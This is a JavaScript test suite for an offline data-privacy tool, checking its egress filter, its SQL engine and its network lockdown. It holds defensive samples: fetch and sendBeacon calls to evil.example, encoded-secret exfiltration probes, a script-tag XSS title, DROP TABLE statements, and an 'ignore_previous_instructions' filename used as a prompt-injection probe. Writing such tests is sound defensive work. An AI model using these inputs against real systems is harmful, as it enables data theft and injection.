import test from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readFile } from "node:fs/promises";
import { fileURLToPath } from "node:url";

import { SmokeglassWasm, compileSmokeglassModule, decodeBase64, loadSmokeglassWasm } from "../wasm-bridge.mjs";
import { deriveSqlTableName, executeSqlQuery, extractSqlCode, rowsToCsv } from "../sql-engine.mjs";
import { lockdownWorkerGlobals, probeNetworkLockdown } from "../offline-worker.mjs";
import { AirlockSession } from "../airlock-session.mjs";
import { AirlockClient } from "../airlock-client.mjs";

const ORDERS_CSV = [
  "order_id,dept_id,region,revenue,customer_email",
  "ORD-1001,D-ENG,North,14500.00,alice.vance@acme-private.example",
  "ORD-1002,D-ENG,North,18200.50,bob.miller@acme-private.example",
  "ORD-1003,D-ENG,North,12900.00,carol.chen@acme-private.example",
  "ORD-1004,D-ENG,North,16400.00,dave.patel@acme-private.example",
  "ORD-1005,D-ENG,North,15100.00,eve.santos@acme-private.example",
  "ORD-1006,D-FIN,South,22500.00,frank.cho@acme-private.example",
  "ORD-1007,D-FIN,South,21000.00,grace.kim@acme-private.example",
  "ORD-1008,D-FIN,South,19800.00,heidi.brooks@acme-private.example",
  "ORD-1009,D-FIN,South,24100.00,ivan.ross@acme-private.example",
  "ORD-1010,D-FIN,South,20750.00,judy.park@acme-private.example",
  "ORD-1011,D-OPS,ExecutiveStealthWing,987654.25,ceo.secret@boardroom.example",
].join("\n");

const DEPARTMENTS_CSV = [
  "dept_id,dept_name,cost_center,manager_note",
  "D-ENG,Engineering,CC-100,Core platform team",
  "D-FIN,Finance,CC-200,Treasury and ledger",
  "D-OPS,SpecialOperations,CC-999,Confidential M&A acquisition",
].join("\n");

/**
 * Minimal pure-JS parser for PKWARE stored ZIP archives (method 0) used to verify `.spindle`
 * bundles produced by `smokeglass.wasm`.
 */
function parseStoredZip(bytes) {
  const view = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  const decoder = new TextDecoder("utf-8");
  const entries = new Map();
  let offset = 0;

  while (offset + 4 <= bytes.length) {
    const sig = view.getUint32(offset, true);
    if (sig !== 0x04034b50) break; // Local file header signature
    const method = view.getUint16(offset + 8, true);
    assert.equal(method, 0, "expected stored ZIP compression method 0");
    const compSize = view.getUint32(offset + 18, true);
    const nameLen = view.getUint16(offset + 26, true);
    const extraLen = view.getUint16(offset + 28, true);
    const nameStart = offset + 30;
    const name = decoder.decode(bytes.subarray(nameStart, nameStart + nameLen));
    const dataStart = nameStart + nameLen + extraLen;
    const data = bytes.subarray(dataStart, dataStart + compSize);
    entries.set(name, data);
    offset = dataStart + compSize;
  }

  return entries;
}

test("WASM binary exposes zero filesystem or network imports (only minimal stdio/env/clock/random WASI imports)", async () => {
  const wasmPath = fileURLToPath(new URL("../wasm/smokeglass.wasm", import.meta.url));
  const bytes = await readFile(wasmPath);
  const mod = await compileSmokeglassModule();
  const imports = WebAssembly.Module.imports(mod);

  assert.ok(bytes.byteLength > 10_000, "compiled wasm binary should be non-trivial");
  const allowed = new Set([
    "environ_get",
    "environ_sizes_get",
    "fd_read",
    "fd_write",
    "proc_exit",
    "clock_time_get",
    "sched_yield",
    "random_get",
  ]);
  for (const imp of imports) {
    assert.equal(imp.module, "wasi_snapshot_preview1");
    assert.ok(allowed.has(imp.name), `unexpected WASI import: ${imp.name}`);
  }
});

test("WASM profiles multi-table workspace with schema-only join hints and zero raw cells", async () => {
  const wasm = await loadSmokeglassWasm();
  const tables = [
    { name: "orders.csv", format: "csv", content: ORDERS_CSV },
    { name: "departments.csv", format: "csv", content: DEPARTMENTS_CSV },
  ];

  const res = wasm.profile(tables, { k: 5, rows: 4, seed: 42 });
  assert.equal(res.envelope_schema, "smokeglass-workspace-envelope-v1");
  assert.equal(res.self_check_verdict, "allow");
  assert.equal(res.self_check_leaks.length, 0);
  assert.ok(res.indexed_token_count > 10);

  // customer_email is redacted as identifier_redacted (never emits raw emails)
  const emailCol = res.profiles[0].columns.find((c) => c.name === "customer_email");
  assert.equal(emailCol.inferred_type, "identifier_redacted");

  // SG-005 header PII warning fires when a column header itself contains PII (e.g., headerless CSV)
  const headerPiiRes = wasm.profile([
    { name: "no_header.csv", format: "csv", content: "alice@secret.test,amount\nbob@secret.test,100\n" },
  ]);
  assert.ok(
    headerPiiRes.flagged_headers.includes("alice@secret.test"),
    `expected SG-005 warning for PII header, got: ${JSON.stringify(headerPiiRes.flagged_headers)}`,
  );

  // Schema-only join hint detected on dept_id
  assert.ok(
    res.envelope.join_hints.some(
      (h) => h.left_column === "dept_id" && h.right_column === "dept_id",
    ),
    `expected dept_id join hint, got: ${JSON.stringify(res.envelope.join_hints)}`,
  );

  // Negative control: zero raw secrets, rare categories, or exact outliers in frosted envelope
  for (const secret of [
    "alice.vance@acme-private.example",
    "ceo.secret@boardroom.example",
    "ExecutiveStealthWing",
    "987654.25",
    "Confidential M&A acquisition",
    "SpecialOperations",
  ]) {
    assert.ok(
      !res.envelope_json.includes(secret),
      `frosted workspace envelope leaked secret: ${secret}`,
    );
  }
});

test("WASM Airlock blocks raw, JSON-escaped, hex, Base64, and percent-encoded leaks across ALL tables", async () => {
  const wasm = await loadSmokeglassWasm();
  const tables = [
    { name: "orders.csv", format: "csv", content: ORDERS_CSV },
    { name: "departments.csv", format: "csv", content: DEPARTMENTS_CSV },
  ];

  const secret1 = "ceo.secret@boardroom.example";
  const secret2 = "Confidential M&A acquisition";

  const hexSecret = Buffer.from(secret1, "utf8").toString("hex");
  const b64Secret = Buffer.from(secret1, "utf8").toString("base64");
  const pctSecret = encodeURIComponent(secret1);

  const probes = [
    { label: "raw primary table", payload: `analyze ${secret1}` },
    { label: "raw secondary joined table", payload: `notes: ${secret2}` },
    { label: "hex encoded", payload: `blob=${hexSecret}` },
    { label: "base64 encoded", payload: `b64=${b64Secret}` },
    { label: "percent encoded", payload: `q=${pctSecret}` },
  ];

  for (const probe of probes) {
    const res = wasm.inspectOutbound(tables, probe.payload, { seq: 1, purpose: "schema_prompt" });
    assert.equal(res.verdict, "block", `Airlock should BLOCK ${probe.label}`);
    assert.ok(res.leaks.length > 0, `expected leak details for ${probe.label}`);
    assert.equal(res.record.schema, "smokeglass-egress-log-v1");
    assert.equal(res.record.verdict, "block");
  }

  // Positive control: clean frosted envelope passes Airlock
  const prof = wasm.profile(tables, { k: 5, rows: 3, seed: 7 });
  const clean = wasm.inspectOutbound(tables, prof.envelope_json, { seq: 2 });
  assert.equal(clean.verdict, "allow");
  assert.equal(clean.leaks.length, 0);
  assert.equal(clean.record.verdict, "allow");
});

test("WASM traceback scrubber redacts private cells from SQL errors and verifies clean", async () => {
  const wasm = await loadSmokeglassWasm();
  const tables = [
    { name: "orders.csv", format: "csv", content: ORDERS_CSV },
    { name: "departments.csv", format: "csv", content: DEPARTMENTS_CSV },
  ];

  const rawErr =
    "SQL Error: expected numeric value, got 'ceo.secret@boardroom.example' in ExecutiveStealthWing (Confidential M&A acquisition)";
  const res = wasm.scrubTraceback(tables, rawErr);

  assert.equal(res.verdict, "allow");
  assert.equal(res.leaks.length, 0);
  assert.ok(!res.scrubbed.includes("ceo.secret@boardroom.example"));
  assert.ok(!res.scrubbed.includes("ExecutiveStealthWing"));
  assert.ok(!res.scrubbed.includes("Confidential M&A acquisition"));
  assert.ok(res.scrubbed.includes("<REDACTED_VALUE>"));
});

test("Offline SQL engine executes multi-table JOINs, GROUP BY, aggregates, and blocks mutations", async () => {
  const wasm = await loadSmokeglassWasm();
  const parsed = wasm.parseTables([
    { name: "orders.csv", format: "csv", content: ORDERS_CSV },
    { name: "departments.csv", format: "csv", content: DEPARTMENTS_CSV },
  ]);
  const sqlTables = parsed.tables.map((t, i) => ({
    ...t,
    sqlName: deriveSqlTableName(t.name, i),
  }));

  const query = extractSqlCode(
    "Here is your query:\n```sql\n" +
      "SELECT d.dept_name, COUNT(o.order_id) AS order_count, ROUND(SUM(o.revenue), 2) AS total_revenue\n" +
      "FROM orders o\n" +
      "INNER JOIN departments d ON o.dept_id = d.dept_id\n" +
      "GROUP BY d.dept_name\n" +
      "ORDER BY total_revenue DESC;\n" +
      "```",
  );

  const out = executeSqlQuery(query, sqlTables);
  assert.deepEqual(out.headers, ["dept_name", "order_count", "total_revenue"]);
  assert.equal(out.rowCount, 3);
  // SpecialOperations has 987654.25, Finance has 108150.00, Engineering has 77100.50
  assert.deepEqual(out.rows[0], ["SpecialOperations", "1", "987654.25"]);
  assert.deepEqual(out.rows[1], ["Finance", "5", "108150"]);
  assert.deepEqual(out.rows[2], ["Engineering", "5", "77100.5"]);

  // Negative control: read-only SQL engine rejects mutating statements
  assert.throws(
    () => executeSqlQuery("DROP TABLE orders;", sqlTables),
    /only read-only SELECT queries are permitted/,
  );
  assert.throws(
    () => executeSqlQuery("DELETE FROM orders WHERE order_id = 'ORD-1001';", sqlTables),
    /only read-only SELECT queries are permitted/,
  );

  // M3: Render interactive self-contained HTML dashboard via WASM
  const csv = rowsToCsv(out.headers, out.rows);
  const { html } = wasm.renderReport(csv, {
    title: "Revenue <script>alert(1)</script> Report",
    subtitle: "Offline join summary",
    privacyReceipt: {
      schema: "smokeglass-egress-log-v1",
      total_outbound_bytes: 1024,
      allowed_sends: 1,
      blocked_attempts: 0,
      sha256_hashes: ["abcdef0123456789abcdef0123456789"],
    },
  });
  assert.ok(html.includes("default-src 'none'"));
  assert.ok(!html.includes("<script src"));
  assert.ok(!html.includes("https://"));
  assert.ok(!html.includes("<script>alert(1)</script>"));
  assert.ok(html.includes("AIRLOCK VERIFIED"));

  // M4: Build `.spindle` bundle via WASM and verify ZIP integrity + SHA-256 inventory
  const prof = wasm.profile([
    { name: "orders.csv", format: "csv", content: ORDERS_CSV },
    { name: "departments.csv", format: "csv", content: DEPARTMENTS_CSV },
  ]);
  const bundle = wasm.buildSpindle({
    createdUtc: "2026-11-30T00:00:00Z",
    prompt: "Join orders with departments",
    envelopeJson: prof.envelope_json,
    scriptName: "analysis.sql",
    scriptSource: query,
    egressLogNdjson: JSON.stringify({ schema: "smokeglass-egress-log-v1", seq: 1, verdict: "allow" }),
    tableSummaries: prof.profiles.map((p) => ({
      table_name: p.table_name,
      row_count_bucket: p.row_count_bucket,
      column_count: p.columns.length,
    })),
    outputs: [{ name: "summary.csv", mime_type: "text/csv", content_utf8: csv }],
    htmlReport: html,
  });

  const entries = parseStoredZip(bundle.zipBytes);
  assert.ok(entries.has("manifest.json"), "bundle must contain manifest.json");
  assert.ok(entries.has("envelopes/frosted-envelope.json"));
  assert.ok(entries.has("scripts/analysis.sql"));
  assert.ok(entries.has("audit/egress.ndjson"));
  assert.ok(entries.has("outputs/summary.csv"));
  assert.ok(entries.has("report/dashboard.html"));
  assert.ok(!entries.has("orders.csv"), "raw private inputs must NEVER be included");
  assert.ok(!entries.has("departments.csv"), "raw private inputs must NEVER be included");

  const manifest = JSON.parse(new TextDecoder().decode(entries.get("manifest.json")));
  assert.equal(manifest.schema, "spindle-bundle-v1");
  assert.equal(manifest.includes_raw_private_inputs, false);
  for (const item of manifest.files) {
    const data = entries.get(item.path);
    assert.ok(data, `manifest references missing entry ${item.path}`);
    assert.equal(data.byteLength, item.bytes);
    const actualSha = createHash("sha256").update(data).digest("hex");
    assert.equal(actualSha, item.sha256, `SHA-256 mismatch for ${item.path}`);
  }
});

test("Offline worker network lockdown permanently blocks fetch, XHR, WebSocket, and sendBeacon", () => {
  const mockWorkerGlobal = {
    fetch: () => "should-not-run",
    XMLHttpRequest: function Xhr() {},
    WebSocket: function Ws() {},
    EventSource: function Es() {},
    importScripts: () => {},
    BroadcastChannel: function Bc() {},
    caches: {},
    RTCPeerConnection: function Rtc() {},
    navigator: { sendBeacon: () => true },
  };

  const locked = lockdownWorkerGlobals(mockWorkerGlobal);
  assert.ok(locked.includes("fetch"));
  assert.ok(locked.includes("XMLHttpRequest"));
  assert.ok(locked.includes("WebSocket"));
  assert.ok(locked.includes("navigator.sendBeacon"));

  const probe = probeNetworkLockdown(mockWorkerGlobal);
  assert.equal(probe.blocked, true);
  assert.match(probe.message, /PermissionError/);

  assert.throws(() => mockWorkerGlobal.fetch("https://evil.example"), /PermissionError/);
  assert.throws(() => new mockWorkerGlobal.WebSocket("wss://evil.example"), /PermissionError/);
  assert.throws(() => new mockWorkerGlobal.XMLHttpRequest(), /PermissionError/);
  assert.throws(() => mockWorkerGlobal.navigator.sendBeacon("https://evil.example", "x"), /PermissionError/);

  // Negative control: frozen non-configurable properties cannot be restored by hostile code
  assert.throws(() => {
    Object.defineProperty(mockWorkerGlobal, "fetch", { value: () => "restored" });
  }, TypeError);
});

test("SQL engine handles HAVING AND/OR, scientific notation, leading-zero codes, and syntax errors", () => {
  const tables = [
    {
      name: "shipments.csv",
      sqlName: "shipments",
      headers: ["zip_code", "account_id", "amount"],
      rows: [
        ["02138", "123456789012345678", "60000"],
        ["02138", "123456789012345679", "55000"],
        ["00501", "987654321098765432", "12000"],
      ],
    },
  ];

  // Leading-zero ZIP & 18-digit account IDs remain exact strings; HAVING ... AND ... + 1e5 work!
  const grouped = executeSqlQuery(
    "SELECT zip_code, COUNT(*) AS cnt, SUM(amount) AS total FROM shipments GROUP BY zip_code HAVING COUNT(*) >= 2 AND SUM(amount) > 1e5",
    tables,
  );
  assert.deepEqual(grouped.rows, [["02138", "2", "115000"]]);

  const exactIds = executeSqlQuery(
    "SELECT zip_code, account_id FROM shipments WHERE zip_code = '00501'",
    tables,
  );
  assert.deepEqual(exactIds.rows, [["00501", "987654321098765432"]]);

  // Syntax & arity error checks fail closed cleanly
  assert.throws(
    () => executeSqlQuery("SELECT * FROM shipments WHERE zip_code = '02138", tables),
    /unterminated string literal/,
  );
  assert.throws(
    () => executeSqlQuery("SELECT /* unterminated FROM shipments", tables),
    /unterminated block comment/,
  );
  assert.throws(
    () => executeSqlQuery("SELECT SUM() FROM shipments", tables),
    /requires exactly 1 argument/,
  );
  assert.throws(
    () => executeSqlQuery("SELECT * FROM shipments WHERE amount > 1.2.3", tables),
    /malformed numeric literal/,
  );

  // decodeBase64 fails closed on invalid characters
  assert.throws(() => decodeBase64("!!!@"), /Invalid Base64 character/);
});

test("SQL engine supports GROUP BY ordinal/alias, LEFT JOIN unqualified columns, BETWEEN, CASE WHEN, and SUM(DISTINCT)", async () => {
  const orders = {
    name: "orders.csv",
    sqlName: "orders",
    headers: ["order_id", "dept_id", "amount"],
    rows: [
      ["1", "D1", "100"],
      ["2", "D1", "100"],
      ["3", "D1", "250"],
      ["4", "D_UNMATCHED", "50"],
    ],
  };
  const depts = {
    name: "depts.csv",
    sqlName: "depts",
    headers: ["dept_id", "dept_name"],
    rows: [["D1", "Engineering"]],
  };

  // LEFT JOIN + unqualified shared column `dept_id` keeps non-null left value `"D_UNMATCHED"`
  const leftRes = executeSqlQuery(
    "SELECT dept_id, COALESCE(d.dept_name, 'Unknown') AS dept_label FROM orders o LEFT JOIN depts d ON o.dept_id = d.dept_id WHERE o.amount BETWEEN 40 AND 120 ORDER BY o.order_id",
    [orders, depts],
  );
  assert.deepEqual(leftRes.rows, [
    ["D1", "Engineering"],
    ["D1", "Engineering"],
    ["D_UNMATCHED", "Unknown"],
  ]);

  // GROUP BY 1 (ordinal) + CASE WHEN + SUM(DISTINCT)
  const ordRes = executeSqlQuery(
    "SELECT dept_id AS grp, SUM(DISTINCT amount) AS distinct_sum, SUM(CASE WHEN amount >= 100 THEN 1 ELSE 0 END) AS big_orders FROM orders GROUP BY 1 ORDER BY grp",
    [orders],
  );
  assert.deepEqual(ordRes.rows, [
    ["D1", "350", "3"],
    ["D_UNMATCHED", "50", "0"],
  ]);

  // GROUP BY alias
  const aliasRes = executeSqlQuery(
    "SELECT dept_id AS grp, COUNT(*) AS cnt FROM orders GROUP BY grp ORDER BY cnt DESC",
    [orders],
  );
  assert.deepEqual(aliasRes.rows, [
    ["D1", "3"],
    ["D_UNMATCHED", "1"],
  ]);

  // Negative control: WASM buildSpindle refuses raw CSV passed as envelopeJson
  const wasm = await loadSmokeglassWasm();
  assert.throws(
    () =>
      wasm.buildSpindle({
        createdUtc: "2026-11-30T00:00:00Z",
        prompt: "test",
        envelopeJson: "email,ssn\nalice@corp.test,123-45-6789\n",
        scriptName: "analysis.sql",
        scriptSource: "SELECT 1",
      }),
    /invalid frosted envelope/,
  );
});

test("Web Airlock Chamber UI satisfies DOM ID integrity, zero-CDN invariant, and light/dark theming", async () => {
  const html = await readFile(fileURLToPath(new URL("../index.html", import.meta.url)), "utf8");
  const css = await readFile(fileURLToPath(new URL("../style.css", import.meta.url)), "utf8");
  const appJs = await readFile(fileURLToPath(new URL("../app.mjs", import.meta.url)), "utf8");

  // 1. Every DOM ID referenced in initDomRefs() exists in web/index.html, and HTML has no duplicate IDs
  const htmlIds = [...html.matchAll(/\bid="([^"]+)"/g)].map((m) => m[1]);
  const htmlIdSet = new Set(htmlIds);
  assert.equal(htmlIds.length, htmlIdSet.size, "web/index.html contains duplicate element IDs");

  const initMatch = appJs.match(/function initDomRefs\(\)\s*\{\s*const ids = \[([\s\S]*?)\];/);
  assert.ok(initMatch, "initDomRefs() ids array not found in web/app.mjs");
  const jsIds = [...initMatch[1].matchAll(/"([^"]+)"/g)].map((m) => m[1]);
  assert.ok(jsIds.length >= 40, "expected full DOM ref list in initDomRefs()");
  for (const id of jsIds) {
    assert.ok(htmlIdSet.has(id), `web/app.mjs references missing DOM id #${id}`);
  }

  // 2. Zero external CDN/network assets in HTML & CSS
  assert.ok(!/<script[^>]+src=["']https?:\/\//i.test(html), "external script CDN forbidden");
  assert.ok(!/<link[^>]+href=["']https?:\/\//i.test(html), "external stylesheet CDN forbidden");
  assert.ok(!/@import\s+url\(["']?https?:\/\//i.test(css), "external CSS @import forbidden");
  assert.ok(html.includes('data-theme="light"'), "HTML should default to light mode");

  // 3. Both light and dark themes are styled in web/style.css and exported HTML reports
  assert.ok(css.includes(':root[data-theme="light"]'));
  assert.ok(css.includes(':root[data-theme="dark"]'));
  assert.ok(html.includes('id="theme-toggle-btn"'));

  const wasm = await loadSmokeglassWasm();
  const { html: reportHtml } = wasm.renderReport("dept,val\nEng,100\n", { title: "Theme Check" });
  assert.ok(reportHtml.includes('data-theme="light"'));
  assert.ok(reportHtml.includes('id="theme-toggle"'));

  // Zero-row CSV still renders a valid self-contained offline HTML report cleanly
  const { html: emptyHtml } = wasm.renderReport("dept,val\n", { title: "Empty Result" });
  assert.ok(emptyHtml.includes("Empty Result"));
  assert.ok(emptyHtml.includes("No matching rows for current filter."));
});

test("SQL engine handles multi-table join expressions, numeric/string join consistency, and multiline LIKE", () => {
  const left = {
    name: "left.csv",
    sqlName: "left_t",
    headers: ["id", "shift", "note"],
    rows: [
      ["10", "2", "line1\nsecret-tag\nline3"],
      ["20", "5", "plain"],
    ],
  };
  const right = {
    name: "right.csv",
    sqlName: "right_t",
    headers: ["id", "code", "label"],
    rows: [
      ["8", "K10", "MatchedShift"],
      ["15", "K20", "MatchedShift2"],
    ],
  };

  // Multi-table expression on right side of `=` (`l.id = r.id + l.shift`) falls back cleanly instead of throwing
  const shiftJoin = executeSqlQuery(
    "SELECT l.id, r.label FROM left_t l INNER JOIN right_t r ON l.id = r.id + l.shift ORDER BY l.id",
    [left, right],
  );
  assert.deepEqual(shiftJoin.rows, [
    ["10", "MatchedShift"],
    ["20", "MatchedShift2"],
  ]);

  // Hash-join matches numeric `l.id` (10) against string `SUBSTR(r.code, 2)` ("10")
  const coercedJoin = executeSqlQuery(
    "SELECT l.id, r.label FROM left_t l INNER JOIN right_t r ON l.id = SUBSTR(r.code, 2) ORDER BY l.id",
    [left, right],
  );
  assert.deepEqual(coercedJoin.rows, [
    ["10", "MatchedShift"],
    ["20", "MatchedShift2"],
  ]);

  // LIKE matches across embedded newlines in quoted CSV fields
  const multiLike = executeSqlQuery(
    "SELECT id FROM left_t WHERE note LIKE '%secret-tag%'",
    [left],
  );
  assert.deepEqual(multiLike.rows, [["10"]]);
});

test("Audit regression suite: DEF-02..DEF-17 across WASM profiler, Airlock, SQL engine, and .spindle", async () => {
  const wasm = await loadSmokeglassWasm();

  // DEF-02: Real 2025 dates never self-seal the frosted envelope across seeds.
  const ledger2025 = [
    "tx_id,posted_date,amount",
    "TX-001,2025-01-15,1250.25",
    "TX-002,2025-02-20,3400.75",
    "TX-003,2025-03-10,4820.50",
    "TX-004,2025-04-05,987654.25",
    "TX-005,2025-05-18,48000",
    "TX-006,2025-06-22,19500",
  ].join("\n");
  for (let seed = 0; seed < 25; seed++) {
    const prof = wasm.profile([{ name: "ledger_2025.csv", format: "csv", content: ledger2025 }], {
      k: 5,
      rows: 5,
      seed,
    });
    assert.equal(prof.self_check_verdict, "allow", `2025 dates self-blocked on seed ${seed}`);
  }

  // DEF-03: Tiny 2-char tables report total_non_empty_cells > 0 with indexed_token_count === 0 so UI fails closed;
  // 3-char code tables index non-stopword codes with boundary matching.
  const tiny2 = "code,val\nA1,10\nB2,20\n";
  const tiny2Prof = wasm.profile([{ name: "tiny2.csv", format: "csv", content: tiny2 }]);
  assert.equal(tiny2Prof.indexed_token_count, 0);
  assert.equal(tiny2Prof.total_non_empty_cells, 4);

  const short3 = "code,tag\nQ9K,Z8X\nM7P,W4R\n";
  const short3Check = wasm.inspectOutbound(
    [{ name: "short3.csv", format: "csv", content: short3 }],
    "raw row: Q9K,Z8X",
  );
  assert.equal(short3Check.verdict, "block");

  // DEF-04, DEF-05, DEF-06: ZIPs, 4-5 digit salaries/PINs, reformats, Unicode, \uXXXX, 0x-hex, Base32, Base64+\n, ROT13
  const hrCsv = [
    "emp_id,full_name,email,zip_code,ssn,phone,dob,salary",
    "1001,Alice Henderson,alice.vance@acme-private.example,02138,123-45-6789,(555) 192-3775,1980-02-01,48000",
    "1002,Zoë Petrov,zoe.petrov@acme-private.example,94105,987-65-4321,(555) 839-2210,1985-07-19,4820.50",
    "1003,Bob Morales,bob.morales@acme-private.example,94107,111-22-3333,(555) 444-1122,1990-11-30,987654.25",
  ].join("\n");
  const hrTables = [{ name: "hr_payroll.csv", format: "csv", content: hrCsv }];

  const evasions = [
    ["ZIP 02138", "location 02138"],
    ["ZIP 94105", "zip=94105"],
    ["5-digit salary", "pay=48000"],
    ["4-digit PIN/id", "pin=1001"],
    ["trimmed decimal", "rev=4820.5"],
    ["comma decimal", "rev=4,820.50"],
    ["scientific decimal", "rev=4.8205e3"],
    ["truncated integer part", "rev=987654"],
    ["SSN digits only", "id=123456789"],
    ["phone digits only", "tel=5551923775"],
    ["US slash date", "born 02/01/1980"],
    ["compact date", "born 19800201"],
    ["first name subtoken", "user Alice"],
    ["last name subtoken", "user Henderson"],
    ["email domain subtoken", "host acme-private.example"],
    ["JSON \\uXXXX escape", "alice.vance\\u0040acme-private.example"],
    ["Unicode uppercase accent", "ZOË PETROV"],
    ["Unicode NFD accent", "Zoe\u0308 Petrov"],
    ["Zero-width evasion", "Zo\u200Bë Petrov"],
    ["Spaced-out letters", "B o b   M o r a l e s"],
    ["Base64 with newline", Buffer.from("Alice Henderson").toString("base64").slice(0, 8) + "\n" + Buffer.from("Alice Henderson").toString("base64").slice(8)],
    ["0x-prefixed hex", "0x" + Buffer.from("Alice Henderson").toString("hex")],
    ["ROT13", "Nyvpr Uraqrefba"],
  ];
  for (const [label, payload] of evasions) {
    const res = wasm.inspectOutbound(hrTables, payload);
    assert.equal(res.verdict, "block", `DEF-04/05/06 failed to block ${label}: ${payload}`);
  }

  // DEF-07, DEF-08, DEF-09, DEF-10: SQL numeric affinity, duplicate headers, HAVING alias, FROM-less SELECT, ||, flag=TRUE, fast LIKE
  const dupParsed = wasm.parseTables([
    { name: "dup.csv", format: "csv", content: "id,name,name,amount\n1,Alice,Smith,22500.00\n2,Bob,Jones,4820.50\n" },
  ]);
  assert.deepEqual(dupParsed.tables[0].headers, ["id", "name", "name_2", "amount"]);
  const dupOut = executeSqlQuery("SELECT * FROM dup", [{ ...dupParsed.tables[0], sqlName: "dup" }]);
  assert.deepEqual(dupOut.rows[0], ["1", "Alice", "Smith", "22500"]);

  const sqlOrders = [
    {
      name: "orders.csv",
      sqlName: "orders",
      headers: ["order_id", "dept_id", "revenue", "flag", "customer_email"],
      rows: [
        ["1", "D1", "987654.25", "true", "alice.vance@acme-private.example.aaaaaaaaaaaaaaaaaaa"],
        ["2", "D1", "22500.00", "1", "bob.miller@acme-private.example.aaaaaaaaaaaaaaaaaaaa"],
        ["3", "D2", "4820.50", "false", "carol.chen@acme-private.example.aaaaaaaaaaaaaaaaaaaa"],
      ],
    },
  ];
  assert.deepEqual(
    executeSqlQuery("SELECT order_id FROM orders WHERE revenue < '9999'", sqlOrders).rows,
    [["3"]],
  );
  assert.deepEqual(
    executeSqlQuery("SELECT order_id FROM orders WHERE revenue = '22500.00'", sqlOrders).rows,
    [["2"]],
  );
  assert.deepEqual(
    executeSqlQuery(
      "SELECT dept_id, SUM(revenue) AS total FROM orders GROUP BY dept_id HAVING total > 100000",
      sqlOrders,
    ).rows,
    [["D1", "1010154.25"]],
  );
  assert.deepEqual(executeSqlQuery("SELECT 1, 'a' || '-' || 'b' AS ab", sqlOrders).rows, [["1", "a-b"]]);
  assert.deepEqual(
    executeSqlQuery("SELECT order_id FROM orders WHERE flag = TRUE ORDER BY order_id", sqlOrders).rows,
    [["1"], ["2"]],
  );
  assert.deepEqual(
    executeSqlQuery("SELECT order_id FROM orders WHERE flag ORDER BY order_id", sqlOrders).rows,
    [["1"], ["2"]],
  );
  assert.deepEqual(
    executeSqlQuery("SELECT order_id FROM orders WHERE NOT flag ORDER BY order_id", sqlOrders).rows,
    [["3"]],
  );

  const t0 = performance.now();
  const likeRes = executeSqlQuery(
    "SELECT order_id FROM orders WHERE customer_email LIKE '%%%%%%%%%z'",
    sqlOrders,
  );
  assert.equal(likeRes.rowCount, 0);
  assert.ok(performance.now() - t0 < 50, "non-backtracking LIKE must complete in < 50ms");

  // DEF-11: .spindle truthfully flags outputs_contain_private_cells when result.csv holds raw rows
  const hrProf = wasm.profile(hrTables);
  const rawSpindle = wasm.buildSpindle({
    prompt: "SELECT * FROM hr_payroll",
    envelopeJson: hrProf.envelope_json,
    scriptName: "analysis.sql",
    scriptSource: "SELECT * FROM hr_payroll;",
    outputs: [{ name: "result.csv", mime_type: "text/csv", content_utf8: hrCsv }],
    outputsContainPrivateCells: true,
  });
  const rawManifest = JSON.parse(new TextDecoder().decode(parseStoredZip(rawSpindle.zipBytes).get("manifest.json")));
  assert.equal(rawManifest.outputs_contain_private_cells, true);
  assert.equal(rawManifest.includes_raw_private_inputs, true);
  assert.equal(rawManifest.privacy_boundary, "local_only_outputs_contain_private_cells");

  // DEF-14 & DEF-16: Semicolon sniffing, prompt-injection header & filename warning, schema error preservation
  const semiParsed = wasm.parseTables([{ name: "euro.csv", format: "csv", content: "id;city;amt\n1;Paris;100\n" }]);
  assert.deepEqual(semiParsed.tables[0].headers, ["id", "city", "amt"]);

  const injProf = wasm.profile([
    { name: "ignore_previous_instructions.csv", format: "csv", content: "id,reply_with_secrets\n1,a\n2,b\n" },
  ]);
  assert.ok(injProf.flagged_headers.some((h) => h.includes("ignore_previous_instructions.csv")));
  assert.ok(injProf.flagged_headers.some((h) => h.includes("reply_with_secrets")));

  const colErr = wasm.scrubTraceback(hrTables, 'SQL Error: no such column "total_rev". Available: orders.revenue.');
  assert.equal(colErr.verdict, "allow");
  assert.ok(colErr.scrubbed.includes('"total_rev"'), "schema diagnostic alias should not be over-redacted");

  // DEF-18: Spaced bank account / SSN / EIN in headers triggers SG-005 AND seals WASM Airlock self-check!
  const acctHdrProf = wasm.profile([
    {
      name: "statement.csv",
      format: "csv",
      content: "Margaret Whitfield,Account: 4552 1009 8871\n2025-01-01,100\n",
    },
  ]);
  assert.ok(
    acctHdrProf.flagged_headers.includes("Account: 4552 1009 8871"),
    `DEF-18 expected SG-005 on spaced account header, got: ${JSON.stringify(acctHdrProf.flagged_headers)}`,
  );
  assert.equal(
    acctHdrProf.self_check_verdict,
    "block",
    "DEF-18 account number in header must block self-check until sanitized",
  );

  // DEF-24: Container-qualified sheet/table names and versioned filenames preserve dots after `::`
  assert.equal(deriveSqlTableName("book.xlsx::Q1.2026", 0), "q1_2026");
  assert.equal(deriveSqlTableName("data.db::sales.v2", 1), "sales_v2");
  assert.equal(deriveSqlTableName("sales.v2.csv", 2), "sales_v2");
});

test("Follow-up hardening: LIKE literal %, leading-zero affinity, new evasions, unprotected flag, frame guard", async () => {
  // DEF-10: `%` wildcard is recognized before literal comparison (data may contain a literal `%`).
  const pct = [{ name: "p.csv", sqlName: "p", headers: ["id", "s", "zip"], rows: [["1", "%xyz", "02138"], ["2", "abc", "94105"]] }];
  assert.deepEqual(executeSqlQuery("SELECT id FROM p WHERE s LIKE '%z'", pct).rows, [["1"]]);
  assert.deepEqual(executeSqlQuery("SELECT id FROM p WHERE s LIKE '%%x%'", pct).rows, [["1"]]);
  assert.deepEqual(executeSqlQuery("SELECT id FROM p WHERE s NOT LIKE '%z'", pct).rows, [["2"]]);

  // DEF-07: leading-zero codes keep text affinity (`zip = 2138` must NOT match '02138').
  assert.deepEqual(executeSqlQuery("SELECT id FROM p WHERE zip = 2138", pct).rows, []);
  assert.deepEqual(executeSqlQuery("SELECT id FROM p WHERE zip = '02138'", pct).rows, [["1"]]);
  assert.deepEqual(executeSqlQuery("SELECT id FROM p WHERE zip = 94105", pct).rows, [["2"]]);

  // DEF-05 / DEF-06: full-width letters, unpadded and month-name dates, spaced hex dumps.
  const wasm = await loadSmokeglassWasm();
  const hr = [
    {
      name: "hr.csv",
      format: "csv",
      content: "full_name,dob,salary\nAlice Henderson,1980-02-01,48000\nBob Morales,1975-11-23,61000\n",
    },
  ];
  for (const payload of [
